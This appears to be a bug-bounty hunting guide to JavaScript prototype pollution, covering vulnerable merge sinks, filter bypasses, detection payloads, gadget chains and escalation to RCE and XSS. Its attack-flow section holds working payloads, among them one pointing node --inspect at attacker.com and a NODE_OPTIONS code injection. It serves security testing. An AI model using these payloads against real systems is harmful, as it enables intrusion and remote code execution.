# 🧬 Prototype Pollution

Every JavaScript object inherits from `Object.prototype`. Polluting this prototype injects properties into every object in the application.
Server-side prototype pollution leads to RCE. Client-side leads to XSS. Both are chronically underreported. Pays $1K–$15K, with RCE chains hitting $30K+.

## Triggers — What to Look For

- **Recursive merge/assign/clone functions**: Libraries like `lodash.merge`, `deepmerge`, `jQuery.extend(true,...)`, and custom deep-copy functions that don't filter `__proto__`
- **JSON.parse with user input feeding into object operations**: Parsed JSON containing `__proto__` keys flows into merge/assign operations
- **Express.js body parsers**: `express.json()` and `qs` query parser both allow nested `__proto__` in request bodies and query strings
- **Configuration objects built from user input**: Settings, preferences, or options objects constructed by merging user-supplied data into defaults
- **Node.js server-side applications**: Server-side PP is far more dangerous — polluted properties persist across requests and affect all users
- **Client-side JS frameworks with deep merge utilities**: React, Vue, Angular apps using utility libraries with vulnerable merge functions

## Mind Training — Patterns from Real Bugs

1. **"__proto__ is the skeleton key — it writes to every object that exists and will ever exist"**
   → When you set `obj.__proto__.isAdmin = true`, every object created from `Object.prototype` now has `isAdmin === true`. Any code checking `if (user.isAdmin)` without `hasOwnProperty()` will see `true` for every user. One property polluted = entire application logic corrupted.

2. **"constructor.prototype is the bypass when __proto__ is filtered"**
   → Many apps block `__proto__` in input validation. But `constructor.prototype` achieves the same effect: `{"constructor": {"prototype": {"isAdmin": true}}}`. Also try `__proto__` URL-encoded (`%5f%5fproto%5f%5f`), or nested in arrays.

3. **"Server-side PP is 10x more dangerous — polluted prototype persists across ALL requests"**
   → Michał Bentkowski (2020), $10,000: Found PP in a Node.js application's settings merge function. Polluting `Object.prototype.shell` affected the `child_process` module's default options — every subsequent `exec()` call across all users' requests used the attacker's shell path. Server-side PP = one request poisons the entire process.

4. **"PP → RCE via child_process gadget — pollute shell and NODE_OPTIONS"**
   → In Node.js, `child_process.exec()` reads default options from the prototype chain. Pollute `Object.prototype.shell` to set the command interpreter, or pollute `Object.prototype.env` with `NODE_OPTIONS=--require=/tmp/evil.js` to inject code into any spawned Node process. PP + child_process = RCE.

5. **"PP → SSTI chain — pollute template engine options to enable code evaluation"**
   → Pollute `Object.prototype.allowProtoMethodsByDefault` or `Object.prototype.allowProtoPropertiesByDefault` in Handlebars to enable prototype method access in templates. Or pollute Pug's `self` option to inject template code. PP alone is Medium; PP → SSTI → RCE is Critical.

6. **"Client-side PP → XSS via innerHTML gadgets"**
   → Pollute `Object.prototype.innerHTML` or `Object.prototype.srcdoc` to inject HTML into elements created with default properties. Libraries like jQuery use `$.extend()` which is vulnerable. If any DOM element reads an undefined property from the prototype chain, the polluted value becomes the rendered content.

7. **"lodash.merge, lodash.set, lodash.defaultsDeep — the holy trinity of PP sinks"**
   → Lodash versions before 4.17.12 had PP in `merge`, `set`, and `defaultsDeep`. Despite patches, custom wrappers around these functions or outdated versions remain in production. `npm audit` catches known versions, but forked/bundled copies often escape detection.

8. **"Query string parsing creates PP via nested bracket syntax"**
   → Express.js with `qs` parser: `?__proto__[isAdmin]=true` or `?constructor[prototype][isAdmin]=true` in the URL query string pollutes the prototype during parsing. No JSON body needed — the URL alone is the attack vector.

9. **"PP in CI/CD tooling = supply chain RCE"**
   → Feng Xiao (2022), multiple programs: Found PP in build tools and package managers. Polluting prototype during `npm install` or build steps injected code into the build process. Every developer and CI/CD pipeline running the tool was affected — supply chain attack via prototype pollution.

10. **"Object.create(null) is the defense — objects without prototypes can't be polluted"**
    → Secure code uses `Object.create(null)` for dictionaries, `Map` instead of plain objects, and `hasOwnProperty()` checks before property access. When auditing, look for the ABSENCE of these defenses — if the code uses `{}` everywhere and merges user input, it's vulnerable.

11. **"PP detection: pollute a canary property and check if unrelated objects have it"**
    → To confirm PP, send `{"__proto__": {"polluted": "yes"}}` and then check if a new empty object `{}` has the `polluted` property. In a black-box test, look for behavior changes: settings being applied globally, error messages changing, or new fields appearing in API responses.

12. **"Recursive freeze doesn't protect — Object.freeze only freezes own properties"**
    → `Object.freeze(config)` prevents modification of `config`'s own properties but doesn't prevent polluting `Object.prototype` through other unfrozen objects. Defense must be at the merge/assign level, not at the object level.


## If You See X -> Test for Y Patterns

| If you see... | Test for... | Real report reference |
|:---|:---|:---|
| Node.js application with JSON parse | Send `{"__proto__": {"isAdmin": true}}` via POST body | Multiple |
| Express.js with body-parser | Query string PP: `?__proto__[isAdmin]=true` | Multiple (2020-2024) |
| lodash.merge or jQuery.extend in JS | Known PP sink library | CVE-2018-3721, lodash |
| Deep merge/clone function | Check if it filters __proto__ and constructor.prototype | Multiple programs |
| Settings/preferences API | Merge user input into defaults object | Michal Bentkowski (2020), $10,000 |
| Client-side JS with utility libs | Check for DOM gadget chains | Multiple (2023) |
| CI/CD pipeline tooling | Build tools running Node.js with merge operations | Feng Xiao (2022) |

## Real-World Attack Flow: Server-Side PP to RCE

```
Step 1: Find a merge endpoint
Request:  POST /api/settings
{"theme": "dark", "__proto__": {"shell": "/proc/self/exe", "argv0": "node --inspect=attacker.com:9229"}}

Step 2: Pollute child_process defaults
All subsequent child_process.exec() calls now use attacker's shell path

Step 3: Alternative: pollute NODE_OPTIONS
Request:  POST /api/settings
{"__proto__": {"env": {"NODE_OPTIONS": "--require=/tmp/evil.js"}}}

Every Node.js process spawned inherits NODE_OPTIONS -> loads evil.js

Step 4: If PP is client-side (browser):
URL:    https://target.com/page?__proto__[innerHTML]=<img+src=x+onerror=alert(1)>
DOM:    Any element reading undefined property innerHTML gets XSS payload
```

## PP Detection Payloads

| Location | Payload | How to check |
|:---|:---|:---|
| JSON body | `{"__proto__": {"polluted": "yes"}}` | Check if new empty objects have `polluted` property |
| Query string | `?__proto__[polluted]=yes` | Check API responses for behavior change |
| URL path | `/api/%5f%5fproto%5f%5f/polluted` | URL-encoded path traversal |
| constructor.prototype | `{"constructor": {"prototype": {"polluted": "yes"}}}` | Bypasses __proto__ filters |
| Array nesting | `[["__proto__"],{"polluted":"yes"}]` | Parsed as nested array+object |

## Gadget Chain: PP to XSS (Client-Side)

| Polluted property | Gadget | Impact |
|:---|:---|:---|
| `innerHTML` | DOM element reading `el.innerHTML` where it's undefined | Injected HTML rendered |
| `srcdoc` | Iframe without srcdoc attribute defaults to polluted value | Cross-origin iframe content |
| `href` | `<a>` tag without href -> redirects to polluted URL | Open redirect |
| `src` | `<img>` tag without src -> loads from polluted URL | XSS via onerror |
| `defaultChecked` | Checkbox defaults to checked -> leaks state via CSS | CSRF token leak |

## Validation Checklist

- [ ] **Pollution confirmed**: Setting `__proto__.testProp` causes a new empty object `{}` to have `testProp` property
- [ ] **Sink identified**: Specific merge/assign/clone function that processes user input without filtering prototype keys
- [ ] **Impact demonstrated**: Polluted property affects application behavior — auth bypass, XSS injection, configuration change, or RCE
- [ ] **Gadget chain documented**: Clear path from pollution to impact (which property, which code reads it, what happens)
- [ ] **Not just theoretical**: Working PoC showing actual behavior change, not just "property appears on objects"

## Escalation Paths

- **PP → Auth bypass**: Pollute `isAdmin`, `role`, `verified`, or `permissions` properties → every authorization check returns true for all users
- **PP → RCE (server-side)**: Pollute `child_process` defaults (shell, env, NODE_OPTIONS) → code execution on every subsequent process spawn
- **PP → SSTI → RCE**: Pollute template engine options to enable unsafe evaluation → template injection becomes possible
- **PP → XSS (client-side)**: Pollute DOM sink properties (innerHTML, src, href) → reflected or stored XSS via prototype chain
- **PP → DoS**: Pollute `toString` or `valueOf` to throw exceptions → crash every object stringification/comparison in the application

## NEXT — Related Classes for Chaining

- **→ [08-ssti.md](08-ssti.md)**: PP → SSTI chain is one of the most reliable escalation paths — pollute template engine options to enable code evaluation
- **→ [03-xss.md](03-xss.md)**: Client-side PP with DOM gadgets = XSS — find the gadget, pollute the property, trigger the render
- **→ [02-auth-bypass.md](02-auth-bypass.md)**: PP on `isAdmin` or `role` properties = instant auth bypass across the entire application
